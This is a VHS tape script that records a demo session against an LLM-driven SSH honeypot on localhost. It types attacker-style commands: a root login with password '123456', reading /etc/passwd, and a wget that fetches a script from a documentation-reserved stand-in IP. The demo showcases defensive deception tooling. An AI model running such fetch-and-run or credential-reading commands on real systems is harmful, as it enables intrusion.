# Records a session with an LLM decoy. The README demo comes from
# quickstart.tape instead. Run from the repository root:
#
#   vhs docs/demo/demo.tape
#
# Start the decoy first: see docs/demo/README.md.
# Never put an API key, endpoint or model name in this file.

Output .tmp/demo-llm.gif

Require ssh

Set Shell "bash"
Set Theme "Catppuccin Mocha"
Set Width 1200
Set Height 600
Set FontSize 18
Set Padding 20
Set TypingSpeed 45ms

# Every reply comes from a live model, so wait for the prompt instead of
# guessing how long it takes. The runtime gives up on a request after 20s.
Set WaitTimeout 25s

# Setup, not recorded.
Hide
Type "clear"
Enter
Sleep 500ms
Show

Sleep 500ms
Type "ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@127.0.0.1 -p 2222"
Sleep 300ms
Enter
Wait+Line /password:\s*$/
Sleep 500ms
Type "123456"
Enter
Wait+Line /\$\s*$/
Sleep 1s

Type "whoami"
Sleep 200ms
Enter
Wait+Line /\$\s*$/
Sleep 1500ms

Type "uname -a"
Sleep 200ms
Enter
Wait+Line /\$\s*$/
Sleep 2s

Type "cat /etc/passwd | head -5"
Sleep 200ms
Enter
Wait+Line /\$\s*$/
Sleep 2500ms

Type "ls -la /var/www"
Sleep 200ms
Enter
Wait+Line /\$\s*$/
Sleep 2500ms

# 203.0.113.0/24 is reserved for documentation (RFC 5737). The decoy only
# generates text: nothing is downloaded.
Type "wget http://203.0.113.10/x.sh"
Sleep 200ms
Enter
Wait+Line /\$\s*$/
Sleep 2500ms

Type "history"
Sleep 200ms
Enter
Wait+Line /\$\s*$/
Sleep 2500ms

Type "exit"
Sleep 200ms
Enter
Wait+Line />\s*$/
Sleep 1500ms
